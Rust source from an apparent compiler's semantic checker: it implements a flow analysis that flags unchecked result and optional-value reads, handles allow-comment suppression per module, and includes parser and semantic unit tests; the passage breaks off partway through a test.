fn apply_facts(flow: &mut UncheckedFlow, try_names: &[String], opt_names: &[String]) {
    for n in try_names {
        if flow.try_vars.contains_key(n) {
            flow.try_vars.insert(n.clone(), true);
        }
    }
    for n in opt_names {
        if flow.opt_vars.contains_key(n) {
            flow.opt_vars.insert(n.clone(), true);
        }
    }
}

/// The eq/ne guard shapes shared by both orientations
/// (`r.ok == true` / `true == r.ok`).
fn eq_guard_facts(probe: &Expr, lit: &Expr, eq: bool) -> Option<GuardFacts> {
    match (probe, lit) {
        (Expr::FieldAccess { object, field, .. }, Expr::BoolLit { value, .. }) if field == "ok" => {
            let Expr::Ident { name, .. } = object.as_ref() else {
                return None;
            };
            let true_side = *value == eq;
            Some(if true_side {
                GuardFacts {
                    try_then: vec![name.clone()],
                    ..Default::default()
                }
            } else {
                GuardFacts {
                    try_else: vec![name.clone()],
                    negated: true,
                    ..Default::default()
                }
            })
        }
        (Expr::FnCall { name, args, .. }, Expr::StringLit { value, .. })
            if name == "type_of" && args.len() == 1 && value == "Unit" =>
        {
            let Expr::Ident { name: v, .. } = &args[0] else {
                return None;
            };
            Some(if eq {
                // type_of(v) == "Unit": the then-branch IS the Unit arm
                GuardFacts {
                    opt_else: vec![v.clone()],
                    negated: true,
                    ..Default::default()
                }
            } else {
                // type_of(v) != "Unit": the then-branch excludes Unit
                GuardFacts {
                    opt_then: vec![v.clone()],
                    ..Default::default()
                }
            })
        }
        _ => None,
    }
}

/// The guard facts of one condition (the PROVEN shapes only).
#[allow(clippy::wildcard_enum_match_arm)] // №802 tail: the proven guard shapes are enumerated; every future Expr variant lands in the catch-all as UNPROVABLE (the conservative posture — an unrecognized condition never marks a branch checked), never as silently proven
fn guard_facts(cond: &Expr) -> GuardFacts {
    match cond {
        Expr::FieldAccess { object, field, .. } if field == "ok" => {
            if let Expr::Ident { name, .. } = object.as_ref() {
                GuardFacts {
                    try_then: vec![name.clone()],
                    ..Default::default()
                }
            } else {
                GuardFacts::default()
            }
        }
        Expr::BinaryOp {
            left,
            op: BinOp::And,
            ..
        } => {
            // `A and B`: the then-branch proves A's then-facts (B was
            // evaluated too, which presupposes A on BOTH backends).
            guard_facts(left)
        }
        Expr::BinaryOp {
            left,
            op: BinOp::Or,
            right,
            ..
        } => {
            // `A or B`: the else-branch proves BOTH arms false.
            let mut a = guard_facts(left);
            let b = guard_facts(right);
            a.try_else.extend(b.try_else);
            a.opt_else.extend(b.opt_else);
            a
        }
        Expr::BinaryOp {
            left,
            op: op @ (BinOp::Eq | BinOp::Ne),
            right,
            ..
        } => {
            let eq = matches!(op, BinOp::Eq);
            for (probe, lit) in [
                (left.as_ref(), right.as_ref()),
                (right.as_ref(), left.as_ref()),
            ] {
                if let Some(f) = eq_guard_facts(probe, lit, eq) {
                    return f;
                }
            }
            GuardFacts::default()
        }
        Expr::FnCall { name, args, .. } if name == "not" && args.len() == 1 => {
            let mut f = guard_facts(&args[0]);
            if !f.is_empty() {
                std::mem::swap(&mut f.try_then, &mut f.try_else);
                std::mem::swap(&mut f.opt_then, &mut f.opt_else);
                f.negated = true;
            }
            f
        }
        // №802 tail: everything unenumerated is honestly "unprovable"
        // (an unrecognized condition never marks a branch checked).
        _ => GuardFacts::default(),
    }
}

/// A top-level return/break/continue in the branch body proves the
/// branch exits (the dominance fact for the negated-guard form).
fn branch_exits(body: &[Statement]) -> bool {
    body.iter().any(|st| {
        matches!(
            st,
            Statement::Return { .. } | Statement::Break | Statement::Continue
        )
    })
}

/// Rebind one variable per its initializer (the runtime-follow rule:
/// a fresh binding carries what the initializer proves — a non-try,
/// non-union initializer drops the old knowledge).
#[allow(clippy::wildcard_enum_match_arm)] // №802 tail: the initializer shapes that PROVE a type are enumerated (Try/Ident-copy/FnCall); everything else (literals, field/index access, struct literals…) honestly proves nothing — the variable stays untracked, the conservative direction
fn bind_unchecked(
    name: &str,
    value: &Expr,
    flow: &mut UncheckedFlow,
    callables: &UncheckedCallables,
) {
    flow.try_vars.remove(name);
    flow.opt_vars.remove(name);
    match value {
        Expr::Try { .. } => {
            flow.try_vars.insert(name.to_string(), false);
        }
        Expr::Ident { name: src, .. } => {
            if let Some(checked) = flow.try_vars.get(src).copied() {
                flow.try_vars.insert(name.to_string(), checked);
            } else if let Some(handled) = flow.opt_vars.get(src).copied() {
                flow.opt_vars.insert(name.to_string(), handled);
            }
        }
        Expr::FnCall { name: callee, .. } => {
            let declared_option = callables
                .returns_raw
                .get(callee)
                .map(|raw| raw_is_option(raw))
                .unwrap_or(false);
            if declared_option || builtin_returns_option(callee) {
                flow.opt_vars.insert(name.to_string(), false);
            }
        }
        _ => {}
    }
}

/// The precise-parameter predicate: the declared spelling parses to a
/// comparable precise type (labels erased, Fluid/Union/Unknown silent).
fn declared_param_precise(raw: &str) -> bool {
    #[allow(clippy::wildcard_enum_match_arm)] // №802 tail: the precise arm is the negation of the three silent shapes (Fluid/Unknown/Union) plus the label erasure — a future Type variant defaults to PRECISE (fires), the fail-closed direction
    fn comparable(ty: &crate::builtins::sig_types::Type) -> bool {
        match ty {
            crate::builtins::sig_types::Type::Labeled(inner, _) => comparable(inner),
            crate::builtins::sig_types::Type::Fluid
            | crate::builtins::sig_types::Type::Unknown
            | crate::builtins::sig_types::Type::Union => false,
            _ => true,
        }
    }
    comparable(&crate::builtins::sig_types::parse_type(raw))
}

#[allow(clippy::wildcard_enum_match_arm)] // №802 tail: the leaf variants (StringLit/FloatLit/BoolLit/Ident/HandleSource) land in the catch-all as no-ops — they carry no sub-expressions and cannot hide a read; a future CONTAINER variant must join the walk loudly
fn walk_expr_unchecked(
    expr: &Expr,
    flow: &UncheckedFlow,
    callables: &UncheckedCallables,
    errors: &mut Vec<SpannedError>,
) {
    match expr {
        Expr::FieldAccess {
            object,
            field,
            span,
        } => {
            if let Expr::Ident { name, .. } = object.as_ref() {
                if field == "value" {
                    if flow.try_vars.get(name) == Some(&false) {
                        errors.push(SpannedError::at(
                            format!(
                                "[UNCHECKED_RESULT] the .value of '{}' is read outside a proven .ok guard — the failed try's value is Unit (the ADR-0142 Struct{{ok, value, error}}): check `if r.ok {{ ... }}` (or early-exit on `r.ok == false`) before reading .value, or suppress with a reason: // allow(unchecked_result): <reason> (naryad №802, ADR-0198)",
                                name
                            ),
                            span.clone(),
                        ));
                    }
                    return; // the Ident object needs no descent
                }
            }
            walk_expr_unchecked(object, flow, callables, errors);
        }
        Expr::IndexAccess {
            object,
            index,
            span,
        } => {
            if let (Expr::Ident { name, .. }, Expr::StringLit { value: key, .. }) =
                (object.as_ref(), index.as_ref())
            {
                if key == "value" && flow.try_vars.get(name) == Some(&false) {
                    errors.push(SpannedError::at(
                        format!(
                            "[UNCHECKED_RESULT] the [\"value\"] read of '{}' is the same unchecked getfield (the failed try's value is Unit): check the .ok guard first, or suppress with a reason: // allow(unchecked_result): <reason> (naryad №802)",
                            name
                        ),
                        span.clone(),
                    ));
                    return;
                }
                if flow.opt_vars.get(name) == Some(&false) {
                    errors.push(SpannedError::at(
                        format!(
                            "[UNCHECKED_OPTION] '{}' may be Unit (the union spelling carries a Unit arm — the ADR-0198 Option<T>) and is indexed where a List is required: handle the Unit arm first (`if type_of(v) == \"Unit\" {{ ... }}`), or suppress with a reason: // allow(unchecked_option): <reason> (naryad №802)",
                            name
                        ),
                        span.clone(),
                    ));
                    return;
                }
            }
            walk_expr_unchecked(object, flow, callables, errors);
            walk_expr_unchecked(index, flow, callables, errors);
        }
        Expr::BinaryOp {
            left,
            op,
            right,
            span,
        } => {
            match op {
                BinOp::And => {
                    walk_expr_unchecked(left, flow, callables, errors);
                    let facts = guard_facts(left);
                    if facts.is_empty() {
                        walk_expr_unchecked(right, flow, callables, errors);
                    } else {
                        let mut rf = flow.clone();
                        apply_facts(&mut rf, &facts.try_then, &facts.opt_then);
                        walk_expr_unchecked(right, &rf, callables, errors);
                    }
                }
                BinOp::Eq | BinOp::Ne => {
                    walk_expr_unchecked(left, flow, callables, errors);
                    walk_expr_unchecked(right, flow, callables, errors);
                }
                _ => {
                    // The arithmetic/ordering T positions: a Unit arm
                    // refuses loudly at runtime on BOTH backends.
                    walk_expr_unchecked(left, flow, callables, errors);
                    walk_expr_unchecked(right, flow, callables, errors);
                    for operand in [left.as_ref(), right.as_ref()] {
                        if let Expr::Ident { name, .. } = operand {
                            if flow.opt_vars.get(name) == Some(&false) {
                                errors.push(SpannedError::at(
                                    format!(
                                        "[UNCHECKED_OPTION] '{}' may be Unit (the union spelling carries a Unit arm — the ADR-0198 Option<T>) and is used where a value is required ('{}'): handle the Unit arm first (`if type_of(v) == \"Unit\" {{ ... }}`), project through to_string, or suppress with a reason: // allow(unchecked_option): <reason> (naryad №802)",
                                        name, op
                                    ),
                                    operand.span().clone(),
                                ));
                            }
                        }
                    }
                    let _ = span;
                }
            }
        }
        Expr::FnCall { name, args, .. } => {
            for a in args {
                walk_expr_unchecked(a, flow, callables, errors);
            }
            // The declared-parameter T positions: a union-with-Unit
            // argument in a precise (non-union) declared param.
            if let Some(params) = callables.params_raw.get(name) {
                for (i, a) in args.iter().enumerate() {
                    let Some(p) = params.get(i) else { continue };
                    if !declared_param_precise(p) {
                        continue;
                    }
                    if let Expr::Ident { name: v, .. } = a {
                        if flow.opt_vars.get(v) == Some(&false) {
                            errors.push(SpannedError::at(
                                format!(
                                    "[UNCHECKED_OPTION] '{}' may be Unit (the union spelling carries a Unit arm) and is passed to the declared '{}' parameter of '{}': handle the Unit arm first, or suppress with a reason: // allow(unchecked_option): <reason> (naryad №802)",
                                    v, p, name
                                ),
                                a.span().clone(),
                            ));
                        }
                    }
                }
            }
        }
        Expr::QualifiedCall { args, .. } => {
            for a in args {
                walk_expr_unchecked(a, flow, callables, errors);
            }
        }
        Expr::List { items, .. } => {
            for i in items {
                walk_expr_unchecked(i, flow, callables, errors);
            }
        }
        Expr::StructLit { fields, .. } => {
            for v in fields.values() {
                walk_expr_unchecked(v, flow, callables, errors);
            }
        }
        Expr::IfElse {
            condition,
            then_branch,
            else_branch,
            ..
        } => {
            walk_expr_unchecked(condition, flow, callables, errors);
            let facts = guard_facts(condition);
            let mut then_flow = flow.clone();
            apply_facts(&mut then_flow, &facts.try_then, &facts.opt_then);
            walk_expr_unchecked(then_branch, &then_flow, callables, errors);
            let mut else_flow = flow.clone();
            apply_facts(&mut else_flow, &facts.try_else, &facts.opt_else);
            walk_expr_unchecked(else_branch, &else_flow, callables, errors);
        }
        Expr::BlockIfElse {
            condition,
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            // The expression-form block-if: the branches are walked for
            // their findings, but the outer flow is NOT rejoined (the
            // expression context holds an immutable flow; a branch may
            // not run at all — the conservative posture, the stage-1
            // cloned-env discipline).
            let ei: Vec<(&Expr, &Vec<Statement>)> =
                else_ifs.iter().map(|(c, b)| (c.as_ref(), b)).collect();
            let mut branch_flow = flow.clone();
            walk_if_block_unchecked(
                condition,
                then_body,
                &ei,
                else_body.as_ref(),
                &mut branch_flow,
                callables,
                errors,
            );
        }
        Expr::MatchExpr {
            scrutinee,
            arms,
            else_body,
            ..
        } => {
            walk_expr_unchecked(scrutinee, flow, callables, errors);
            let ok_probe = match_arm_ok_var(scrutinee);
            for arm in arms {
                let mut af = flow.clone();
                if let (Some(v), MatchArm::Exact(s, _)) = (ok_probe.as_ref(), arm) {
                    if s == "true" {
                        apply_facts(&mut af, std::slice::from_ref(v), &[]);
                    }
                }
                for st in arm.body() {
                    walk_stmt_unchecked(st, &mut af, callables, errors);
                }
            }
            if let Some(eb) = else_body {
                let mut ef = flow.clone();
                walk_stmts_unchecked(eb, &mut ef, callables, errors);
            }
        }
        Expr::Try { expr, .. } => {
            walk_expr_unchecked(expr, flow, callables, errors);
        }
        Expr::ProvBind { inner, .. } => {
            walk_expr_unchecked(inner, flow, callables, errors);
        }
        // №802 tail: the leaf shapes carry no sub-expressions and no
        // access sites — nothing to walk; a future CONTAINER variant
        // must join the walk loudly.
        _ => {}
    }
}

/// The try-var an `r.ok` probe names (the match-on-ok guard support).
fn match_arm_ok_var(scrutinee: &Expr) -> Option<String> {
    if let Expr::FieldAccess { object, field, .. } = scrutinee {
        if field == "ok" {
            if let Expr::Ident { name, .. } = object.as_ref() {
                return Some(name.clone());
            }
        }
    }
    None
}

/// The shared if/else-block walk (the statement form and the
/// BlockIfElse expression share the exact branch discipline). The
/// else-if chain arrives as borrowed pairs — the two AST forms carry
/// `(Expr, Vec<Statement>)` vs `(Box<Expr>, Vec<Statement>)`.
fn walk_if_block_unchecked(
    condition: &Expr,
    then_body: &[Statement],
    else_ifs: &[(&Expr, &Vec<Statement>)],
    else_body: Option<&Vec<Statement>>,
    flow: &mut UncheckedFlow,
    callables: &UncheckedCallables,
    errors: &mut Vec<SpannedError>,
) {
    walk_expr_unchecked(condition, flow, callables, errors);
    let facts = guard_facts(condition);
    let mut then_flow = flow.clone();
    apply_facts(&mut then_flow, &facts.try_then, &facts.opt_then);
    walk_stmts_unchecked(then_body, &mut then_flow, callables, errors);
    let mut else_flow = flow.clone();
    apply_facts(&mut else_flow, &facts.try_else, &facts.opt_else);
    for (cond, body) in else_ifs {
        // The else-if chain: each condition is evaluated in the
        // pre-state (conservative — the earlier branches may have
        // run); its body carries its own guard facts.
        walk_expr_unchecked(cond, flow, callables, errors);
        let ef = guard_facts(cond);
        let mut chain_flow = flow.clone();
        apply_facts(&mut chain_flow, &ef.try_then, &ef.opt_then);
        walk_stmts_unchecked(body, &mut chain_flow, callables, errors);
    }
    match else_body {
        Some(eb) => {
            walk_stmts_unchecked(eb, &mut else_flow, callables, errors);
            if else_ifs.is_empty() {
                // The intersection join: a variable is checked after
                // the if/else only when BOTH branches proved it.
                for (k, checked) in flow.try_vars.clone() {
                    let t = then_flow.try_vars.get(&k).copied();
                    let e = else_flow.try_vars.get(&k).copied();
                    if checked {
                        flow.try_vars.insert(k, t == Some(true) && e == Some(true));
                    }
                }
                for (k, handled) in flow.opt_vars.clone() {
                    let t = then_flow.opt_vars.get(&k).copied();
                    let e = else_flow.opt_vars.get(&k).copied();
                    if !handled {
                        flow.opt_vars.insert(k, t == Some(true) && e == Some(true));
                    }
                }
            }
        }
        None => {
            // No else: NO join (the if may skip; the branch's knowledge
            // must not leak). The negated-guard dominance applies —
            // `if r.ok == false { return … }` / `if type_of(v) == "Unit"
            // { return … }` make the code AFTER the if carry the
            // else-facts.
            if facts.negated && branch_exits(then_body) && else_ifs.is_empty() {
                apply_facts(flow, &facts.try_else, &facts.opt_else);
            }
        }
    }
}

fn walk_stmt_unchecked(
    st: &Statement,
    flow: &mut UncheckedFlow,
    callables: &UncheckedCallables,
    errors: &mut Vec<SpannedError>,
) {
    match st {
        Statement::LetBinding { name, value, .. } => {
            walk_expr_unchecked(value, flow, callables, errors);
            bind_unchecked(name, value, flow, callables);
        }
        Statement::Assign { name, value, .. } => {
            walk_expr_unchecked(value, flow, callables, errors);
            bind_unchecked(name, value, flow, callables);
        }
        Statement::IfThen {
            condition, body, ..
        } => {
            walk_expr_unchecked(condition, flow, callables, errors);
            let facts = guard_facts(condition);
            let mut body_flow = flow.clone();
            apply_facts(&mut body_flow, &facts.try_then, &facts.opt_then);
            walk_stmts_unchecked(body, &mut body_flow, callables, errors);
            // The negated-guard dominance: `if not(r.ok) { return ... }`
            // makes the code AFTER the if carry the else-facts.
            if facts.negated && branch_exits(body) {
                apply_facts(flow, &facts.try_else, &facts.opt_else);
            }
        }
        Statement::IfElseBlock {
            condition,
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            let ei: Vec<(&Expr, &Vec<Statement>)> = else_ifs.iter().map(|(c, b)| (c, b)).collect();
            walk_if_block_unchecked(
                condition,
                then_body,
                &ei,
                else_body.as_ref(),
                flow,
                callables,
                errors,
            );
        }
        Statement::While {
            condition, body, ..
        } => {
            walk_expr_unchecked(condition, flow, callables, errors);
            let mut body_flow = flow.clone();
            walk_stmts_unchecked(body, &mut body_flow, callables, errors);
            // The loop may run zero times: the body's knowledge does
            // not leak (the stage-1 discipline).
        }
        Statement::Each {
            variable,
            iterable,
            body,
            ..
        }
        | Statement::EachWithIndex {
            item_var: variable,
            iterable,
            body,
            ..
        } => {
            // The iterable is a T position (a List is required).
            if let Expr::Ident { name, .. } = iterable {
                if flow.opt_vars.get(name) == Some(&false) {
                    errors.push(SpannedError::at(
                        format!(
                            "[UNCHECKED_OPTION] '{}' may be Unit (the union spelling carries a Unit arm) and is iterated where a List is required: handle the Unit arm first, or suppress with a reason: // allow(unchecked_option): <reason> (naryad №802)",
                            name
                        ),
                        iterable.span().clone(),
                    ));
                }
            }
            let _ = variable;
            walk_expr_unchecked(iterable, flow, callables, errors);
            let mut body_flow = flow.clone();
            walk_stmts_unchecked(body, &mut body_flow, callables, errors);
        }
        Statement::Match {
            scrutinee,
            arms,
            else_body,
            ..
        } => {
            walk_expr_unchecked(scrutinee, flow, callables, errors);
            let ok_probe = match_arm_ok_var(scrutinee);
            for arm in arms {
                let mut af = flow.clone();
                if let (Some(v), MatchArm::Exact(s, _)) = (ok_probe.as_ref(), arm) {
                    if s == "true" {
                        apply_facts(&mut af, std::slice::from_ref(v), &[]);
                    }
                }
                for st in arm.body() {
                    walk_stmt_unchecked(st, &mut af, callables, errors);
                }
            }
            if let Some(eb) = else_body {
                let mut ef = flow.clone();
                walk_stmts_unchecked(eb, &mut ef, callables, errors);
            }
        }
        Statement::Return { value, .. } | Statement::ExprStmt { expr: value, .. } => {
            walk_expr_unchecked(value, flow, callables, errors);
        }
        Statement::Memorize(m) => walk_expr_unchecked(&m.value, flow, callables, errors),
        Statement::Forget(f) => walk_expr_unchecked(&f.query, flow, callables, errors),
        Statement::Relate(r) => {
            walk_expr_unchecked(&r.from, flow, callables, errors);
            walk_expr_unchecked(&r.to, flow, callables, errors);
        }
        Statement::Break | Statement::Continue => {}
    }
}

fn walk_stmts_unchecked(
    stmts: &[Statement],
    flow: &mut UncheckedFlow,
    callables: &UncheckedCallables,
    errors: &mut Vec<SpannedError>,
) {
    for st in stmts {
        walk_stmt_unchecked(st, flow, callables, errors);
    }
}

/// №897: the per-declaration UNCHECKED walk — the ONE body of the
/// №802 entry below, factored out so the run gate's per-module
/// suppression can re-walk a single module's declarations under the
/// MERGED callables surface. The walk is per-declaration by
/// construction (a fresh `UncheckedFlow` per statement-bearing body;
/// the callables map is read-only), so a module's findings computed
/// here are byte-identical to its segment of the merged check's
/// UNCHECKED block.
#[allow(clippy::wildcard_enum_match_arm)] // №802 tail: the walker descends only into the statement-bearing bodies (the deny-pass coverage set); the silent arm is the documented no-body set (learnable templates, flows, entity/schema declaratives) — a future declaration with statements JOINS this match at the next audit
fn unchecked_findings_for(
    declarations: &[Declaration],
    callables: &UncheckedCallables,
) -> Vec<SpannedError> {
    let mut errors: Vec<SpannedError> = Vec::new();
    for decl in declarations {
        match decl {
            Declaration::Pattern(p) => {
                let mut flow = UncheckedFlow::default();
                walk_stmts_unchecked(&p.body, &mut flow, callables, &mut errors);
            }
            Declaration::Tool(t) => {
                for m in &t.methods {
                    let mut flow = UncheckedFlow::default();
                    walk_stmts_unchecked(&m.body, &mut flow, callables, &mut errors);
                }
            }
            Declaration::Test(t) => {
                let mut flow = UncheckedFlow::default();
                walk_stmts_unchecked(&t.body, &mut flow, callables, &mut errors);
            }
            Declaration::Hook(h) => {
                let mut flow = UncheckedFlow::default();
                walk_stmts_unchecked(&h.body, &mut flow, callables, &mut errors);
            }
            Declaration::MlogServer(srv) => {
                for r in &srv.routes {
                    let mut flow = UncheckedFlow::default();
                    walk_stmts_unchecked(&r.body, &mut flow, callables, &mut errors);
                }
            }
            Declaration::OnDeny(d) => {
                let mut flow = UncheckedFlow::default();
                walk_stmts_unchecked(&d.body, &mut flow, callables, &mut errors);
            }
            // Learnable patterns are prompt templates (no statement
            // body); flows are declarative; everything else carries no
            // user statements.
            _ => {}
        }
    }
    errors
}

/// №802: the entry — walk every statement-bearing declaration body.
pub fn check_unchecked_uses(declarations: &[Declaration], errors: &mut Vec<SpannedError>) {
    let callables = UncheckedCallables::collect(declarations);
    errors.extend(unchecked_findings_for(declarations, &callables));
}

/// №802: the suppression filter — removes the [UNCHECKED_RESULT] /
/// [UNCHECKED_OPTION] findings the explicit allow-comments sanction.
///
/// The MECHANISM is textual by necessity: the parser's expression
/// spans are the historical `Span::unknown()` across the board
/// (expr.rs carries zero `from_pest` calls — the recorded hole; the
/// span propagation is its own movement), so an error cannot name its
/// line. The filter instead matches the access TEXT: an allow-comment
/// line `// allow(unchecked_result): <reason>` sanctions the read of
/// the named variable ON THAT LINE (the trailing form) or ON THE NEXT
/// LINE (the dedicated-comment form). The reason must be non-empty —
/// a bare allow is NOT a suppression. The per-(code, variable) QUOTA
/// caps over-suppression: a comment's weight is the number of reads
/// on its ONE access line — several reads on the same line are
/// sanctioned as a unit, two adjacent access lines need two comments
/// (one comment cannot launder two lines). The
/// comments sit in the program text (visible at review, the naryad
/// wording); the multi-file honest limitation (an imported module's
/// identical access text) is recorded in the naryad report.
pub fn filter_suppressed_unchecked(errors: Vec<SpannedError>, source: &str) -> Vec<SpannedError> {
    /// The (code, variable) a finding names — `None` for foreign messages.
    fn unchecked_ref_of(message: &str) -> Option<(&'static str, String)> {
        let code = if message.contains("[UNCHECKED_RESULT]") {
            "unchecked_result"
        } else if message.contains("[UNCHECKED_OPTION]") {
            "unchecked_option"
        } else {
            return None;
        };
        // The first quoted name after the marker: 'r'.
        let start = message.match_indices('\'').next()?.0;
        let rest = &message[start + 1..];
        let end = rest.find('\'')?;
        let var = &rest[..end];
        if var.is_empty() || !var.chars().all(|c| c.is_alphanumeric() || c == '_') {
            return None;
        }
        Some((code, var.to_string()))
    }

    /// The access probe: HOW MANY reads of the variable the
    /// allow-comment on line `idx` sanctions. The preferred access
    /// line is the comment's OWN line (the trailing form); only when
    /// it carries no probe does the NEXT line count (the dedicated
    /// comment form) — one comment is one access LINE, so two
    /// adjacent access lines cannot share one comment (the
    /// multi-line laundering stays closed), while several reads on
    /// the SAME line are sanctioned as a unit (the specimen shape:
    /// `str(outer.value.ok)` + `outer.value.error.code` on one line).
    fn comment_weight(lines: &[&str], idx: usize, code: &str, var: &str) -> usize {
        fn probe_count(ln: &str, code: &str, var: &str) -> usize {
            if code == "unchecked_result" {
                let dot = format!("{}.value", var);
                if ln.contains(&dot) {
                    return ln.matches(&dot).count();
                }
                ln.matches(&format!("{}[", var)).count()
            } else {
                word_count(ln, var)
            }
        }
        if idx < lines.len() {
            let same = probe_count(lines[idx], code, var);
            if same > 0 {
                return same;
            }
        }
        if idx + 1 < lines.len() {
            probe_count(lines[idx + 1], code, var)
        } else {
            0
        }
    }

    /// The word-boundary occurrence count.
    fn word_count(line: &str, word: &str) -> usize {
        let chars: Vec<char> = line.chars().collect();
        let w: Vec<char> = word.chars().collect();
        if w.is_empty() || w.len() > chars.len() {
            return 0;
        }
        let mut n = 0;
        for i in 0..=(chars.len() - w.len()) {
            if chars[i..i + w.len()] == w[..] {
                let before_ok = i == 0 || !(chars[i - 1].is_alphanumeric() || chars[i - 1] == '_');
                let j = i + w.len();
                let after_ok = j >= chars.len() || !(chars[j].is_alphanumeric() || chars[j] == '_');
                if before_ok && after_ok {
                    n += 1;
                }
            }
        }
        n
    }

    let lines: Vec<&str> = source.lines().collect();
    // The allow-comment lines: (line index, code) — the reason must be
    // non-empty (a bare allow is not a suppression).
    let token_of = |code: &str| {
        if code == "unchecked_result" {
            "allow(unchecked_result):"
        } else {
            "allow(unchecked_option):"
        }
    };
    let allow_lines: Vec<(usize, &'static str)> = lines
        .iter()
        .enumerate()
        .filter_map(|(i, ln)| {
            for code in ["unchecked_result", "unchecked_option"] {
                let token = token_of(code);
                if let Some(pos) = ln.find(token) {
                    if !ln[pos + token.len()..].trim().is_empty() {
                        return Some((i, code));
                    }
                }
            }
            None
        })
        .collect();

    // The suppression quota per (code, variable): the number of
    // matching allow-comments (one comment sanctions ONE site).
    let mut quota: std::collections::HashMap<(String, String), usize> =
        std::collections::HashMap::new();
    let mut used: std::collections::HashMap<(String, String), usize> =
        std::collections::HashMap::new();
    let mut kept = Vec::with_capacity(errors.len());
    for err in errors {
        match unchecked_ref_of(&err.message) {
            Some((code, var)) => {
                let key = (code.to_string(), var.clone());
                let q = *quota.entry(key.clone()).or_insert_with(|| {
                    allow_lines
                        .iter()
                        .filter(|(_i, c)| *c == code)
                        .map(|(i, _)| comment_weight(&lines, *i, code, &var))
                        .sum()
                });
                let u = used.entry(key).or_insert(0);
                if *u < q {
                    *u += 1; // the comment spends its sanction
                    continue;
                }
                kept.push(err);
            }
            None => kept.push(err),
        }
    }
    kept
}

/// №897: the run/serve gate's per-module suppression surface — the
/// №802 multi-file honest limitation is closed on the run path.
///
/// The bug shape: the №523 gate checked the MERGED surface (entry ++
/// statically-resolved imports) but ran `filter_suppressed_unchecked`
/// against the ENTRY source text only — an allow-comment sitting in an
/// imported module was invisible to the gate, so a program that is
/// clean under `mlog check` refused at `mlog run` (the checked surface
/// and the run gate disagreed — exactly what lib.rs's №802 note
/// forbids).
///
/// THE FIX CONTRACT (the naryad ask): the suppression filter applies
/// PER MODULE — each finding is sanctioned only by the allow-comments
/// of ITS OWN module's source. The mechanism is exact, not heuristic:
/// the UNCHECKED walk is per-declaration (a fresh `UncheckedFlow` per
/// statement-bearing body; the callables map is read-only), so a
/// module's findings computed under the MERGED callables surface are
/// byte-identical to its segment of the merged check's UNCHECKED block.
/// The unchanged `filter_suppressed_unchecked` (per-line quota,
/// non-empty-reason rule) runs per module source; the gate's own error
/// list keeps its order — an UNCHECKED finding survives iff its
/// module's own filter kept an identical finding (the message-multiset
/// consumption), every other kind passes through untouched. One module's
/// allow-comment cannot launder another module's access (the
/// №802 multi-line laundering rule, now also cross-file).
pub fn filter_suppressed_unchecked_per_module(
    errors: Vec<SpannedError>,
    entry_declarations: &[Declaration],
    entry_source: &str,
    module_groups: &[ImportModuleGroup],
) -> Vec<SpannedError> {
    // The merged callables surface: groups ++ entry == the merged list
    // the №523 gate checked (the collision-filtered landing included).
    let mut merged_surface: Vec<Declaration> = Vec::new();
    for group in module_groups {
        merged_surface.extend(group.declarations.iter().cloned());
    }
    merged_surface.extend(entry_declarations.iter().cloned());
    let callables = UncheckedCallables::collect(&merged_surface);

    // The per-module SANCTIONED-multiset: the №802 filter runs UNCHANGED
    // per module source; the findings it DROPPED (the sanctioned ones)
    // are counted by message (the total-minus-kept multiset difference).
    // The scan below then removes from the gate's own error list exactly
    // those UNCHECKED findings some module's own comments sanction.
    let mut sanctioned: std::collections::HashMap<String, usize> = std::collections::HashMap::new();
    let mut bank = |findings: Vec<SpannedError>, source: &str| {
        let mut total: std::collections::HashMap<String, usize> = std::collections::HashMap::new();
        for e in &findings {
            *total.entry(e.message.clone()).or_insert(0) += 1;
        }
        let kept = filter_suppressed_unchecked(findings, source);
        let mut keptm: std::collections::HashMap<String, usize> = std::collections::HashMap::new();
        for e in kept {
            *keptm.entry(e.message).or_insert(0) += 1;
        }
        for (msg, c) in total {
            let k = keptm.get(&msg).copied().unwrap_or(0);
            if c > k {
                *sanctioned.entry(msg).or_insert(0) += c - k;
            }
        }
    };
    for group in module_groups {
        let findings = unchecked_findings_for(&group.declarations, &callables);
        bank(findings, &group.source);
    }
    let entry_findings = unchecked_findings_for(entry_declarations, &callables);
    bank(entry_findings, entry_source);

    // Scan the gate's errors IN ORDER: an UNCHECKED finding (the same
    // message-marker class the №802 filter matches) is dropped iff its
    // module's own filter sanctioned it; every other kind passes
    // through untouched.
    let mut kept = Vec::with_capacity(errors.len());
    for err in errors {
        let is_unchecked_class = err.message.contains("[UNCHECKED_RESULT]")
            || err.message.contains("[UNCHECKED_OPTION]");
        if is_unchecked_class {
            let left = sanctioned.get_mut(&err.message);
            match left {
                Some(count) if *count > 0 => {
                    *count -= 1; // the module's own comment sanctions this finding
                    continue;
                }
                _ => kept.push(err),
            }
        } else {
            kept.push(err);
        }
    }
    kept
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_ok_program() {
        let source = r#"
            entity greeting: String = "Hello, Metalogos!"
            pattern SayHello(text: String) -> String { return text }
            flow Main { input: String = greeting -> SayHello -> output }
        "#;
        let decls = crate::parser::parse(source).unwrap();
        let result = check_program(&decls);
        assert!(result.is_ok());
        assert_eq!(result.error_count(), 0);
    }

    #[test]
    fn test_undefined_type() {
        let source = r#"
            entity m: UnknownType = { text: "hi" }
        "#;
        let decls = crate::parser::parse(source).unwrap();
        let result = check_program(&decls);
        assert!(!result.is_ok());
        assert!(result
            .errors
            .iter()
            .any(|e| e.message.contains("unknown type")));
    }

    #[test]
    fn test_adapt_target_not_found() {
        let source = r#"
            adapt NonExistent add_example("in", "out")
        "#;
        let decls = crate::parser::parse(source).unwrap();
        let result = check_program(&decls);
        assert!(!result.is_ok());
        assert!(result
            .errors
            .iter()
            .any(|e| e.message.contains("not found")));
    }

    #[test]
    fn test_duplicate_pattern() {
        let source = r#"
            pattern Foo(x: String) -> String { return x }
            pattern Foo(y: String) -> String { return y }
        "#;
        let decls = crate::parser::parse(source).unwrap();
        let result = check_program(&decls);
        assert!(!result.is_ok());
        assert!(result
            .errors
            .iter()
            .any(|e| e.message.contains("duplicate pattern")));
    }

    // ── Phase 6 semantic tests ────────────────────────────────

    #[test]
    fn test_mlogserver_valid() {
        let source = r#"
mlogserver {
  port: 8080
  middleware: [session, csrf, security_headers]
  route "/" method=GET { return "Hello" }
}
"#;
        let decls = crate::parser::parse(source).unwrap();
        let result = check_program(&decls);
        assert!(result.is_ok(), "errors: {:?}", result.errors);
    }

    #[test]
    fn test_mlogserver_unknown_middleware() {
        let source = r#"
mlogserver {
  middleware: [bogus_middleware]
